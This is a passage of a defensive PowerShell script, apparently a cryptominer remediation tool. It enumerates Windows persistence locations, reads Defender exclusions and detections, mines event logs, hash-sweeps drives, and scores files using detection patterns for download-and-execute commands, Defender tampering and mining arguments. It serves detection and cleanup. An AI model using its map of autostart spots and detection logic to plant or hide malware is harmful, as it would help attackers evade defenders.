    $regRoots = @('HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run','HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce',
                  'HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run','HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\RunOnce',
                  'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run')
    try { foreach ($sid in @(Get-ChildItem Registry::HKEY_USERS -ErrorAction Stop | Where-Object { $_.PSChildName -match '^S-1-5-21-[\d-]+$|^S-1-5-(18|19|20)$' })) {
            $regRoots += "Registry::HKEY_USERS\$($sid.PSChildName)\Software\Microsoft\Windows\CurrentVersion\Run"
            $regRoots += "Registry::HKEY_USERS\$($sid.PSChildName)\Software\Microsoft\Windows\CurrentVersion\RunOnce" } } catch {}
    $regErr = 0
    foreach ($rk in $regRoots) {
        try { if (Test-Path -LiteralPath $rk) { $props = Get-ItemProperty -LiteralPath $rk -ErrorAction Stop
            foreach ($pp in $props.PSObject.Properties) { if ($pp.Name -notlike 'PS*') {
                [void]$list.Add([pscustomobject]@{ Type='RunKey'; Name="$rk\$($pp.Name)"; Command=[string]$pp.Value; State=''; Key=@{Path=$rk;Value=$pp.Name} }) } } } } catch { $regErr++ }
    }
    try { $wl = Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon' -ErrorAction Stop
          foreach ($n in 'Userinit','Shell') { [void]$list.Add([pscustomobject]@{ Type='Winlogon'; Name="Winlogon\$n"; Command=[string]$wl.$n; State=''; Key=@{Value=$n} }) } } catch { $regErr++ }
    try { foreach ($k in @(Get-ChildItem 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options' -ErrorAction Stop)) {
            $d = (Get-ItemProperty -LiteralPath $k.PSPath -ErrorAction SilentlyContinue).Debugger
            if ($d) { [void]$list.Add([pscustomobject]@{ Type='IFEO'; Name=$k.PSChildName; Command=[string]$d; State=''; Key=@{Path=$k.PSPath} }) } } } catch { $regErr++ }
    if ($regErr) { Add-Coverage 'Registry autostarts' 'Partial' "$regErr locations unreadable" } else { Add-Coverage 'Registry autostarts' 'OK' '' }
    # Startup folders
    $sf = @(Join-Path $env:ProgramData 'Microsoft\Windows\Start Menu\Programs\StartUp')
    try { foreach ($u in @(Get-ChildItem (Join-Path $env:SystemDrive 'Users') -Directory -ErrorAction Stop)) { $sf += Join-Path $u.FullName 'AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup' } } catch {}
    $sh = $null; try { $sh = New-Object -ComObject WScript.Shell } catch {}
    foreach ($d in $sf) { if (Test-Path -LiteralPath $d) { foreach ($f in @(Get-ChildItem -LiteralPath $d -File -Force -ErrorAction SilentlyContinue)) {
        $cmd = $f.FullName
        if ($f.Extension -eq '.lnk' -and $sh) { try { $l = $sh.CreateShortcut($f.FullName); $cmd = ($f.FullName + ' -> ' + $l.TargetPath + ' ' + $l.Arguments).Trim() } catch {} }
        [void]$list.Add([pscustomobject]@{ Type='StartupFolder'; Name=$f.FullName; Command=$cmd; State=''; Key=@{Path=$f.FullName} }) } } }
    Add-Coverage 'Startup folders' 'OK' ''
    # WMI permanent event subscriptions
    try {
        $binds = @(Get-CimInstance -Namespace root\subscription -ClassName __FilterToConsumerBinding -ErrorAction Stop)
        foreach ($c in @(Get-CimInstance -Namespace root\subscription -ClassName __EventConsumer -ErrorAction Stop)) {
            $cmd = (@($c.CommandLineTemplate, $c.ExecutablePath, $c.ScriptText, $c.ScriptFileName) | Where-Object { $_ }) -join ' '
            if (-not $cmd) { continue }
            [void]$list.Add([pscustomobject]@{ Type='WMI'; Name=("$($c.CimClass.CimClassName):$($c.Name)"); Command=$cmd; State=("bindings=" + @($binds | Where-Object { "$($_.Consumer)" -match [regex]::Escape([string]$c.Name) }).Count); Key=@{ConsumerClass=$c.CimClass.CimClassName;ConsumerName=$c.Name} })
        }
        Add-Coverage 'WMI subscriptions' 'OK' ''
    } catch { Add-Coverage 'WMI subscriptions' 'Failed' $_.Exception.Message }
    return @($list)
}
function Get-DefenderState {
    $d = [ordered]@{ Available=$false; Active=$false; Status=''; Detections=@(); ExclusionPath=@(); ExclusionProcess=@(); ExclusionExtension=@(); ExclusionsReadable=$true }
    if (-not (Get-Command Get-MpComputerStatus -ErrorAction SilentlyContinue)) { $d.Status='Defender cmdlets not present'; Add-Coverage 'Defender' 'Skipped' $d.Status; return $d }
    try { $s = Get-MpComputerStatus -ErrorAction Stop; $d.Available=$true; $d.Active = [bool]($s.AMServiceEnabled -and $s.AntivirusEnabled)
          $d.Status = "AMService=$($s.AMServiceEnabled) AV=$($s.AntivirusEnabled) RTP=$($s.RealTimeProtectionEnabled) Tamper=$($s.IsTamperProtected) Sig=$($s.AntivirusSignatureVersion) Mode=$($s.AMRunningMode)" } catch { $d.Status = 'Get-MpComputerStatus failed: ' + $_.Exception.Message }
    try {
        $threats = @{}; foreach ($t in @(Get-MpThreat -ErrorAction SilentlyContinue)) { $threats[[string]$t.ThreatID] = $t.ThreatName }
        $det = @()
        foreach ($x in @(Get-MpThreatDetection -ErrorAction Stop)) { foreach ($r in @($x.Resources)) {
            $rs = [string]$r
            if ($rs -match '^(?i)(file|containerfile|process|startup|regkey|service|task|wmi)\s*:_?(.*)$') {
                $kind = $matches[1].ToLower(); $rest = $matches[2]; $path = $null
                if ($kind -in 'file','containerfile') { $path = Normalize-Path (($rest -split '->')[0]) }
                elseif ($kind -eq 'process') { $pp = @(Get-PathsFromText $rest); if ($pp.Count) { $path = $pp[0] } }
                $det += [pscustomobject]@{ Kind=$kind; Path=$path; Raw=$rs; Threat=$threats[[string]$x.ThreatID]; Time=(Utc $x.InitialDetectionTime); Action=[string]$x.CleaningActionID }
            } } }
        $d.Detections = $det
    } catch { Add-Coverage 'Defender detections' 'Failed' $_.Exception.Message }
    try { $p = Get-MpPreference -ErrorAction Stop
          foreach ($n in 'ExclusionPath','ExclusionProcess','ExclusionExtension') { $v = @($p.$n | Where-Object { $_ }); if ($v | Where-Object { $_ -match '^N/A' }) { $d.ExclusionsReadable = $false; $v=@() }; $d[$n] = $v }
    } catch { $d.ExclusionsReadable = $false }
    if (-not $d.ExclusionsReadable) { Add-Coverage 'Defender exclusions' 'Partial' 'Exclusions not readable (requires Administrator)' } else { Add-Coverage 'Defender exclusions' 'OK' '' }
    Add-Coverage 'Defender' ($(if ($d.Available) {'OK'} else {'Partial'})) $d.Status
    return $d
}
function Get-CommandHistory {
    $h = New-Object System.Collections.ArrayList; $since = (Get-Date).AddDays(-45)
    $sources = @(
        @{Log='Windows PowerShell'; Id=400; Field='HostApplication'},
        @{Log='Microsoft-Windows-PowerShell/Operational'; Id=4104; Field='ScriptBlock'},
        @{Log='Security'; Id=4688; Field='Process'},
        @{Log='Microsoft-Windows-Sysmon/Operational'; Id=1; Field='Process'},
        @{Log='Microsoft-Windows-Sysmon/Operational'; Id=3; Field='Network'},
        @{Log='Microsoft-Windows-Sysmon/Operational'; Id=11; Field='FileCreate'})
    foreach ($s in $sources) {
        try {
            $ev = @(Get-WinEvent -FilterHashtable @{LogName=$s.Log; Id=$s.Id; StartTime=$since} -MaxEvents 8000 -ErrorAction Stop)
            $selfIds = @{}
            if ($s.Field -eq 'ScriptBlock') { foreach ($e in $ev) { $tx=[string]$e.Properties[2].Value; if ($tx.Contains('Webdade-Miner-Remediation') -or $tx.Contains('WD_ARGS')) { $selfIds[[string]$e.Properties[3].Value]=1 } } }
            foreach ($e in $ev) {
                if ($s.Field -eq 'ScriptBlock' -and $selfIds.ContainsKey([string]$e.Properties[3].Value)) { continue }
                if ($s.Field -eq 'HostApplication' -and $e.Message -match 'WD_SELF') { continue }
                $text = ''; $parent=''; $image=''; $dest=''
                switch ($s.Field) {
                    'HostApplication' { if ($e.Message -match 'HostApplication=(.*)') { $text = $matches[1].Trim() } }
                    'ScriptBlock'     { $text = [string]$e.Properties[2].Value }
                    'Process'         { if ($s.Log -eq 'Security') { $image=[string]$e.Properties[5].Value; $text=[string]$e.Properties[8].Value; $parent=[string]$e.Properties[13].Value }
                                        else { $image=[string]$e.Properties[4].Value; $text=[string]$e.Properties[10].Value; $parent=[string]$e.Properties[20].Value } }
                    'Network'         { $image=[string]$e.Properties[4].Value; $dest=([string]$e.Properties[14].Value + ':' + [string]$e.Properties[16].Value) }
                    'FileCreate'      { $image=[string]$e.Properties[4].Value; $text=[string]$e.Properties[5].Value }
                }
                if ($text -or $dest) { [void]$h.Add([pscustomobject]@{ Source="$($s.Log)/$($s.Id)"; RecordId=$e.RecordId; TimeUtc=(Utc $e.TimeCreated); Text=$text; Image=$image; Parent=$parent; Dest=$dest }) }
            }
            Add-Coverage "Event log $($s.Log) $($s.Id)" 'OK' "$($ev.Count) events (45 days)"
        } catch {
            $m = $_.Exception.Message
            if ($m -match 'No events were found') { Add-Coverage "Event log $($s.Log) $($s.Id)" 'OK' '0 events' }
            elseif ($m -match 'no event log|not an event log|could not be found|not exist') { Add-Coverage "Event log $($s.Log) $($s.Id)" 'Unavailable' 'log not present on this system' }
            else { Add-Coverage "Event log $($s.Log) $($s.Id)" 'Failed' $m }
        }
    }
    return @($h)
}
function Get-IisLogDirs {
    $dirs = @(Join-Path $env:SystemDrive 'inetpub\logs\LogFiles')
    try { $cfg = [IO.File]::ReadAllText((Join-Path $env:windir 'System32\inetsrv\config\applicationHost.config'))
          foreach ($m in [regex]::Matches($cfg,'(?i)<logFile[^>]*directory="([^"]+)"')) { $dirs += [Environment]::ExpandEnvironmentVariables($m.Groups[1].Value) } } catch {}
    return @($dirs | Select-Object -Unique | Where-Object { Test-Path -LiteralPath $_ })
}

# ---------------- file system sweeps ----------------
function Invoke-HashSweep($ctx,[string[]]$roots,$hashes) {
    $sizes = New-Object 'System.Collections.Generic.HashSet[long]'; $byHash=@{}
    foreach ($h in $hashes) { [void]$sizes.Add([long]$h.Size); $byHash[$h.Sha] = $h }
    $res = [ordered]@{ FilesSeen=0; Hashed=0; Matches=0; DirErrors=0; ErrorSamples=(New-Object System.Collections.ArrayList); Engine='powershell' }
    Initialize-Fast
    if ($script:Fast) {
        try {
            $threads = [Math]::Max(2,[Math]::Min([Environment]::ProcessorCount,8))
            $lines = [WdFast]::Sweep([string[]]@($roots),[long[]]@($sizes),[string[]]@($ctx.ExcludeRoots),[int]$threads)
            foreach ($l in $lines) {
                $q = $l.Split([char[]]'|',3)
                if ($q[0] -eq 'H') { if ($byHash.ContainsKey($q[1])) { $res.Matches++; [void](Add-Cand $ctx $q[2] 'drive hash sweep' 'HASH' ("SHA-256 matches incident file: " + $byHash[$q[1]].Desc)) } }
                elseif ($q[0] -eq 'E') { [void]$res.ErrorSamples.Add($l.Substring(2)) }
                elseif ($q[0] -eq 'S') { $z = $l.Split([char[]]'|'); $res.FilesSeen=[long]$z[1]; $res.Hashed=[long]$z[2]; $res.DirErrors=[long]$z[3] }
            }
            $res.Engine = "compiled, $threads threads"
            return $res
        } catch { $res.ErrorSamples.Clear(); $res.Matches = 0; $script:Fast = $false; $script:FastError = "sweep: $($_.Exception.Message)" }
    }
    foreach ($root in $roots) {
        $stack = New-Object System.Collections.Stack; $stack.Push((New-Object IO.DirectoryInfo($root)))
        while ($stack.Count -gt 0) {
            $d = $stack.Pop()
            $skip = $false; foreach ($x in $ctx.ExcludeRoots) { if (($d.FullName.TrimEnd('\')+'\').StartsWith($x,'OrdinalIgnoreCase')) { $skip=$true } }
            if ($skip) { continue }
            try {
                foreach ($e in $d.EnumerateFileSystemInfos()) {
                    if ($e -is [IO.DirectoryInfo]) { if (-not ($e.Attributes -band [IO.FileAttributes]::ReparsePoint)) { $stack.Push($e) }; continue }
                    $res.FilesSeen++
                    if ($sizes.Contains([long]$e.Length)) {
                        $res.Hashed++
                        try { $sha = (Get-FileHash -LiteralPath $e.FullName -Algorithm SHA256 -ErrorAction Stop).Hash.ToLowerInvariant()
                              if ($byHash.ContainsKey($sha)) { $res.Matches++; [void](Add-Cand $ctx $e.FullName 'drive hash sweep' 'HASH' ("SHA-256 matches incident file: " + $byHash[$sha].Desc)) } }
                        catch { $res.DirErrors++; if ($res.ErrorSamples.Count -lt 25) { [void]$res.ErrorSamples.Add("hash failed: $($e.FullName)") } }
                    }
                }
            } catch { $res.DirErrors++; if ($res.ErrorSamples.Count -lt 25) { [void]$res.ErrorSamples.Add("$($d.FullName): $($_.Exception.Message)") } }
        }
    }
    return $res
}
function Invoke-RecentScan($ctx,[string[]]$roots,[int]$days,[int]$maxDepth,[int]$cap) {
    $exts = @('.exe','.dll','.bat','.cmd','.ps1','.psm1','.vbs','.vbe','.js','.jse','.wsf','.hta','.scr','.json','.aspx','.ashx','.asmx','.config','.lnk')
    $cut = (Get-Date).ToUniversalTime().AddDays(-$days); $n=0; $trunc=$false; $err=0
    $noisy = @('\Microsoft\Windows Defender\','\Package Cache\','\Microsoft\Windows\WER\','\Microsoft\Windows\AppRepository\','\Microsoft\Windows\Start Menu\Programs\','\Local\Microsoft\Edge\','\Local\Google\Chrome\','\Local\Packages\','\Microsoft\Windows\WinX\')
    foreach ($root in $roots) {
        if (-not (Test-Path -LiteralPath $root)) { continue }
        $q = New-Object System.Collections.Queue; $q.Enqueue(@((New-Object IO.DirectoryInfo($root)),0))
        while ($q.Count -gt 0) {
            $item = $q.Dequeue(); $d=$item[0]; $depth=$item[1]
            $skip = $false; foreach ($x in $ctx.ExcludeRoots) { if (($d.FullName.TrimEnd('\')+'\').StartsWith($x,'OrdinalIgnoreCase')) { $skip=$true } }
            if ($skip) { continue }
            try { foreach ($e in $d.EnumerateFileSystemInfos()) {
                if ($e -is [IO.DirectoryInfo]) { $fn=$e.FullName+'\'; if ($depth -lt $maxDepth -and -not ($e.Attributes -band [IO.FileAttributes]::ReparsePoint) -and -not ($noisy | Where-Object { $fn.IndexOf($_,[StringComparison]::OrdinalIgnoreCase) -ge 0 })) { $q.Enqueue(@($e,($depth+1))) }; continue }
                if ($exts -contains $e.Extension.ToLowerInvariant() -and ($e.LastWriteTimeUtc -gt $cut -or $e.CreationTimeUtc -gt $cut)) {
                    if ($n -ge $cap) { $trunc = $true; break }
                    [void](Add-Cand $ctx $e.FullName "recent file (<$days d) in $root" $null $null); $n++ } } } catch { $err++ }
            if ($trunc) { break }
        }
    }
    return [pscustomobject]@{ Files=$n; Truncated=$trunc; Errors=$err }
}

# ---------------- correlation engine ----------------
function Invoke-Correlation($ctx,$procs,$conns,$persist,$defender,$history,$hashes) {
    $hashIdx=@{}; foreach ($h in $hashes) { $hashIdx[$h.Sha]=$h }
    $byPid=@{}; foreach ($p in $procs) { $byPid[[int]$p.ProcessId] = $p }
    # --- processes ---
    foreach ($p in $procs) {
        if ([int]$p.ProcessId -le 4 -or [int]$p.ProcessId -eq $PID) { continue }
        $chain=@(); $cur=$p; $guard=0
        while ($cur -and $guard -lt 8) { $pp = $byPid[[int]$cur.ParentProcessId]; if (-not $pp -or $pp.ProcessId -eq $cur.ProcessId) { break }; $chain += $pp.Name; $cur=$pp; $guard++ }
        $chainS = ($chain -join ' <- ')
        $fromIis = ($chain | Where-Object { $_ -ieq 'w3wp.exe' }) -and ($p.Name -notin @('csc.exe','vbc.exe','cvtres.exe','conhost.exe','WerFault.exe','php-cgi.exe','dotnet.exe'))
        $cl = [string]$p.CommandLine
        $netEv = @(); $iocNet = $false
        foreach ($c in @($conns | Where-Object { [int]$_.OwningProcess -eq [int]$p.ProcessId })) {
            $ra=[string]$c.RemoteAddress
            if ($IocIPs -contains $ra) { $netEv += "connection to incident endpoint $ra`:$($c.RemotePort)"; $iocNet = $true }
            elseif ($PoolPorts -contains [int]$c.RemotePort -and -not (Test-PrivateIP $ra)) { $netEv += "connection to common mining-pool port $ra`:$($c.RemotePort)" }
        }
        $minerArgs = [regex]::IsMatch($cl,$RxMinerCmd)
        $dlCmd = [regex]::IsMatch($cl,$RxFetch) -and [regex]::IsMatch($cl,$RxExec)
        $iocCmd = @($IocStrings + $IocDomains | Where-Object { $cl.IndexOf($_,[StringComparison]::OrdinalIgnoreCase) -ge 0 })
        $isHost = $ScriptHosts -contains ([string]$p.Name).ToLower()
        $procDesc = "PID $($p.ProcessId) $($p.Name) parent-chain [$chainS] cmd: " + $(if ($cl.Length -gt 300) { $cl.Substring(0,300)+'...' } else { $cl })
        if ($fromIis -or $iocCmd) { [void]$ctx.HostEvidence.Add("Running process spawned under IIS worker or using incident indicators: $procDesc") }
        if ($p.ExecutablePath -and -not $isHost) {
            $c = Add-Cand $ctx $p.ExecutablePath "running process PID $($p.ProcessId)" $null $null
            if ($c) {
                if (Test-OddWindowsPath $p.ExecutablePath) { $c.Cats['WINODD']=$true }
                [void]$c.Procs.Add([pscustomobject]@{ Pid=[int]$p.ProcessId; Name=$p.Name; Created=$p.CreationDate; Exe=$p.ExecutablePath; Cmd=$cl; Link='image'; Chain=$chainS })
                if ($fromIis) { $c.Cats['PROCESS']=$true; [void]$c.Evidence.Add("process launched under IIS worker (w3wp.exe): $procDesc") }
                if ($minerArgs) { $c.Cats['PROCESS']=$true; $c.Cats['MINERARGS']=$true; [void]$c.Evidence.Add("mining arguments in command line: $procDesc") }
                if ($iocCmd) { $c.Cats['IOCREF']=$true; if ($dlCmd -or $minerArgs) { $c.Cats['IOCCODE']=$true }; [void]$c.Evidence.Add("incident indicator in command line ($($iocCmd -join ', ')): $procDesc") }
                if ($iocNet) { $c.Cats['IOCNET']=$true }
                if ($netEv) { $c.Cats['NETWORK']=$true; foreach ($n in $netEv) { [void]$c.Evidence.Add("$n by PID $($p.ProcessId)") } }
            }
        }
        # files referenced on the command line (scripts run by hosts, or arguments)
        foreach ($rp in (Get-PathsFromText $cl)) {
            if ($p.ExecutablePath -and $rp -ieq (Normalize-Path $p.ExecutablePath)) { continue }
            $c = Add-Cand $ctx $rp "command line of PID $($p.ProcessId) ($($p.Name))" $null $null
            if (-not $c) { continue }
            [void]$c.Procs.Add([pscustomobject]@{ Pid=[int]$p.ProcessId; Name=$p.Name; Created=$p.CreationDate; Exe=$p.ExecutablePath; Cmd=$cl; Link='cmdline'; Chain=$chainS })
            if ($isHost -and ([regex]::IsMatch($cl,$RxHiddenHost) -or $fromIis -or $dlCmd)) { $c.Cats['PROCESS']=$true; [void]$c.Evidence.Add("run by hidden/bypass or IIS-spawned script host: $procDesc") }
            if ($minerArgs) { $c.Cats['PROCESS']=$true; [void]$c.Evidence.Add("mining arguments in command line: $procDesc") }
            if ($isHost -and $netEv) { $c.Cats['NETWORK']=$true; foreach ($n in $netEv) { [void]$c.Evidence.Add("$n by host PID $($p.ProcessId)") } }
        }
    }
    # --- persistence ---
    foreach ($e in $persist) {
        $cmd = [string]$e.Command
        $refs = @(Get-PathsFromText $cmd)
        $pf = [pscustomobject]@{ Entry=$e; Refs=$refs; Inline=@(); Verdict='None'; Reason='' }
        $iocHit = @($IocStrings + $IocDomains | Where-Object { $cmd.IndexOf($_,[StringComparison]::OrdinalIgnoreCase) -ge 0 })
        if ($iocHit) { $pf.Inline += "incident indicator in command: $($iocHit -join ', ')" }
        if ([regex]::IsMatch($cmd,$RxFetch) -and [regex]::IsMatch($cmd,$RxExec)) { $pf.Inline += 'download-and-execute command' }
        if ([regex]::IsMatch($cmd,$RxHiddenHost)) { $pf.Inline += 'hidden/encoded/bypass script host' }
        if ([regex]::IsMatch($cmd,$RxTamper)) { $pf.Inline += 'Defender tampering' }
        if ([regex]::IsMatch($cmd,$RxMinerCmd)) { $pf.Inline += 'mining arguments' }
        foreach ($r in $refs) {
            $c = Add-Cand $ctx $r "$($e.Type): $($e.Name)" $null $null
            if (-not $c) { continue }
            [void]$c.PersistRefs.Add($e)
            if (-not (Test-UnderWindows $r) -and -not (Test-UnderProgramFiles $r)) { $c.Cats['PERSIST']=$true; [void]$c.Evidence.Add("autostart $($e.Type) '$($e.Name)' launches it from a non-system location: $cmd") }
            if ($pf.Inline) { $c.Cats['PERSIST']=$true; [void]$c.Evidence.Add("autostart $($e.Type) '$($e.Name)' has risky command traits ($($pf.Inline -join '; '))") }
        }
        [void]$ctx.Persist.Add($pf)
    }
    # --- Defender ---
    foreach ($d in @($defender.Detections)) {
        if ($d.Path) { $c = Add-Cand $ctx $d.Path 'Defender detection' 'DEFENDER' ("Defender detected '$($d.Threat)' on this file at $($d.Time) ($($d.Raw))"); if ($c) { $c.DefenderThreat = $d.Threat } }
        else { [void]$ctx.HostEvidence.Add("Defender detection not tied to a file: $($d.Threat) $($d.Raw) $($d.Time)") }
    }
    # --- history (event logs) ---
    foreach ($h in $history) {
        $t = [string]$h.Text
        $ioc = @($IocStrings + $IocDomains | Where-Object { ($t + ' ' + $h.Dest).IndexOf($_,[StringComparison]::OrdinalIgnoreCase) -ge 0 })
        $dl  = [regex]::IsMatch($t,$RxFetch) -and [regex]::IsMatch($t,$RxExec)
        $iisParent = (([string]$h.Parent) -match '(?i)\\w3wp\.exe$') -or ($h.Source -match 'Sysmon/Operational/11' -and ([string]$h.Image) -match '(?i)\\w3wp\.exe$' -and $t -match '(?i)\.(exe|dll|ps1|bat|cmd|vbs|js|hta)$')
        if ($ioc -or ($dl -and ($h.Source -match 'PowerShell')) -or $iisParent) {
            $short = $(if ($t.Length -gt 240) { $t.Substring(0,240)+'...' } else { $t })
            [void]$ctx.HostEvidence.Add("History $($h.Source) rec $($h.RecordId) $($h.TimeUtc): " + $(if ($ioc) {"[incident indicator $($ioc -join ',')] "} else {''}) + $(if ($iisParent) {"[parent w3wp.exe] "} else {''}) + "$short $($h.Image) $($h.Dest)")
            $paths = @(Get-PathsFromText $t); if ($h.Image -and ($iisParent -or $ioc)) { $paths += Normalize-Path $h.Image }
            foreach ($rp in ($paths | Where-Object { $_ } | Select-Object -Unique)) {
                if ($ScriptHosts -contains ([IO.Path]::GetFileName($rp)).ToLower()) { continue }
                $c = Add-Cand $ctx $rp "event log $($h.Source) rec $($h.RecordId)" 'HISTORY' "referenced by suspicious logged command at $($h.TimeUtc) ($($h.Source) record $($h.RecordId))"
                if ($c -and $ioc) { $c.Cats['IOCREF']=$true; [void]$c.Evidence.Add("logged command referencing it contains incident indicators: $($ioc -join ', ')") }
            }
        }
    }
}

function Measure-Candidate($c,$defender,$hashIdx) {
    # speed: untouched Windows system files with no signal are not hashed, signature-checked or content-scanned
    if ($c.Cats.Count -eq 0 -and (Test-UnderWindows $c.Path)) { $c.Facts = Get-FileFacts $c.Path $true; $c.Protected = $true; return }
    $c.Facts = Get-FileFacts $c.Path $false
    $f = $c.Facts
    if ($f.Sha256 -and $hashIdx.ContainsKey($f.Sha256)) { $c.HashMatch = $hashIdx[$f.Sha256]; $c.Cats['HASH']=$true; [void]$c.Evidence.Add("SHA-256 matches incident file: $($c.HashMatch.Desc)") }
    $c.Protected = ((Test-UnderWindows $c.Path) -or ($f.Sig -eq 'Valid' -and ($f.Signer -match 'O=Microsoft Corporation' -or (Test-UnderProgramFiles $c.Path))))
    # a verified incident hash is exact evidence wherever the file sits; an unsigned program running from an unusual Windows subfolder is not "system"
    if ($c.Cats.ContainsKey('HASH')) { $c.Protected = $false }
    if ($c.Cats.ContainsKey('WINODD')) {
        if ($f.Sig -eq 'Valid') { $c.Cats.Remove('WINODD') }
        else { $c.Protected = $false; $c.Cats['PROCESS']=$true; [void]$c.Evidence.Add("executable without a valid signature ($($f.Sig)) is running from a non-standard Windows subfolder") }
    }
    if ($f.Exists -and $f.Size -le 64MB -and -not ($c.Protected -and $c.Cats.Count -eq 0)) {
        $s = Get-StaticIndicators $c.Path; $c.Static = $s
        if ($s.Error -eq 'SELFCOPY') { $c.Cats.Clear(); $c.Weak.Clear(); [void]$c.Evidence.Add('copy of this remediation tool (ignored)'); return }
        if ($s.Error) { [void]$c.Evidence.Add("static read failed: $($s.Error)") }
        if ($s.Miner.Count -ge 2) { $c.Cats['STATIC']=$true; $c.Cats['MINERCONTENT']=$true; [void]$c.Evidence.Add("miner content indicators: $($s.Miner -join ' | ')") }
        if ($s.Downloader) { $c.Cats['STATIC']=$true; [void]$c.Evidence.Add('download-and-execute code in file') }
        if ($s.Tamper) { $c.Cats['STATIC']=$true; [void]$c.Evidence.Add('Defender exclusion/disable code in file') }
        if ($s.Watchdog) { [void]$c.Weak.Add('process watchdog / relaunch logic in file') }
        if ($s.Ioc.Count) { $c.Cats['IOCREF']=$true; [void]$c.Evidence.Add("contains incident indicators: $($s.Ioc -join ', ')"); if ($s.Downloader -or $s.Tamper -or $s.Miner.Count -ge 2) { $c.Cats['IOCCODE']=$true } }
    }
    # Defender exclusions covering this file
    foreach ($x in @($defender.ExclusionPath)) { $xp = Normalize-Path ([string]$x); if (-not $xp) { $xp = [string]$x }; $xp = $xp.TrimEnd('\')
        if ($xp -and ($c.Path -ieq $xp -or $c.Path.StartsWith($xp+'\','OrdinalIgnoreCase'))) { $c.Cats['DEFENDER_EXCL']=$true; [void]$c.Exclusions.Add(@{Type='Path';Value=$x}); [void]$c.Evidence.Add("Defender path exclusion covers it: $x") } }
    foreach ($x in @($defender.ExclusionProcess)) { $xs=[string]$x
        $xn = Normalize-Path $xs; if ($xs -and (($xn -and $c.Path -ieq $xn) -or $c.Path -ieq $xs -or [IO.Path]::GetFileName($c.Path) -ieq $xs)) { $c.Cats['DEFENDER_EXCL']=$true; [void]$c.Exclusions.Add(@{Type='Process';Value=$x}); [void]$c.Evidence.Add("Defender process exclusion covers it: $x") } }
    # weak signals (never sufficient alone)
    $low = $c.Path.ToLowerInvariant()
    foreach ($ln in $LeadNames) { if ($low.Contains($ln)) { [void]$c.Weak.Add("name/path resembles incident lead '$ln'"); break } }
    if ($f.Exists -and $c.Path -match '(?i)\.(exe|dll|scr)$' -and $f.Sig -ne 'Valid' -and -not $c.Protected) { [void]$c.Weak.Add("unsigned executable ($($f.Sig))") }
    $vi = "$($f.Company) $($f.Description) $($f.OriginalName)"
    if ($f.Exists -and $c.Path -match '(?i)\.(exe|dll|scr)$' -and $vi -match '(?i)Microsoft|Google|Chrome|Mozilla|Firefox' -and $f.Sig -ne 'Valid' -and -not (Test-UnderWindows $c.Path)) { $c.Cats['MASQ']=$true; [void]$c.Weak.Add("version info claims a well-known vendor/product ($($vi.Trim())) but the file is not validly signed (masquerading)") }
}

function Get-Decision($c) {
    # returns @(verdict, reason). Pure function on collected signals.
    if ($c.Cats.ContainsKey('HASH')) { return @('Confirmed','verified incident hash') }
    if ($c.Cats.ContainsKey('DEFENDER') -and -not $c.Protected) { return @('Confirmed',"Microsoft Defender detection tied to this file ($($c.DefenderThreat))") }
    $indep = @('STATIC','IOCREF','PERSIST','PROCESS','NETWORK','DEFENDER_EXCL','HISTORY','DEFENDER') | Where-Object { $c.Cats.ContainsKey($_) }
    $content = @('MINERCONTENT','MINERARGS','IOCCODE','IOCNET','DEFENDER') | Where-Object { $c.Cats.ContainsKey($_) }
    if ($c.Protected) {
        if ($indep.Count -ge 1 -or $c.Weak.Count -ge 2) { return @('Suspicious',"protected/system or validly signed file; never auto-actioned. Signals: $($indep -join ',')") }
        return @('None','')
    }
    $live = (($c.PSObject.Properties.Name -contains 'Procs') -and @($c.Procs).Count -gt 0) -or $c.Cats.ContainsKey('PERSIST')
    if ($c.Cats.ContainsKey('MINERCONTENT') -and $c.Cats.ContainsKey('MASQ') -and $live) { return @('Confirmed','miner components embedded in the file + fake vendor version info without a valid signature + running or set to autostart') }
    if ($indep.Count -ge 3 -and $content.Count -ge 1) { return @('Confirmed',"correlated independent indicators: $($indep -join ' + ') (mining/incident-specific: $($content -join ','))") }
    if ($indep.Count -ge 1) { return @('Suspicious',"insufficient corroboration ($($indep -join ', ')" + $(if ($c.Weak.Count) {"; weak: $($c.Weak -join '; ')"} else {''}) + ')') }
    if ($c.Weak.Count -ge 2) { return @('Suspicious',"weak signals only: $($c.Weak -join '; ')") }
    return @('None','')
}

function Invoke-Detection($ctx,$procs,$conns,$persist,$defender,$history,$hashes,[string[]]$sweepRoots,[string[]]$recentRoots) {
    $hashIdx=@{}; foreach ($h in $hashes) { $hashIdx[$h.Sha]=$h }
    $sweep = $null; $recent=$null
    if ($sweepRoots) { $sweep = Invoke-HashSweep $ctx $sweepRoots $hashes }
    if ($recentRoots) { $recent = Invoke-RecentScan $ctx $recentRoots 60 4 6000 }
    Invoke-Correlation $ctx $procs $conns $persist $defender $history $hashes
    foreach ($c in @($ctx.Cands.Values)) { Measure-Candidate $c $defender $hashIdx }
    foreach ($c in @($ctx.Cands.Values)) { $d = Get-Decision $c; $c.Verdict=$d[0]; $c.Reason=$d[1] }
    # sibling pass: miner/incident content stored in the same (non-shared) folder as a confirmed item
    $confDirs = @($ctx.Cands.Values | Where-Object { $_.Verdict -eq 'Confirmed' -and -not $_.Protected } | ForEach-Object { [IO.Path]::GetDirectoryName($_.Path) } | Select-Object -Unique)
    foreach ($dir in $confDirs) {
        if (Test-SharedDir $dir) { continue }
        foreach ($f in @(Get-ChildItem -LiteralPath $dir -File -Force -ErrorAction SilentlyContinue | Select-Object -First 200)) {
            $c = Add-Cand $ctx $f.FullName "same folder as confirmed item ($dir)" $null $null
            if ($c -and -not $c.Facts) { Measure-Candidate $c $defender $hashIdx; $d = Get-Decision $c; $c.Verdict=$d[0]; $c.Reason=$d[1] }
            if ($c -and $c.Verdict -ne 'Confirmed' -and -not $c.Protected -and ($c.Cats.ContainsKey('MINERCONTENT') -or $c.Cats.ContainsKey('IOCCODE'))) {
                $kinds = (@('MINERCONTENT','IOCCODE') | Where-Object { $c.Cats.ContainsKey($_) }) -join '+'; $c.Verdict='Confirmed'; $c.Reason = "miner/incident content ($kinds) stored with a confirmed item in $dir"
            }
        }
    }
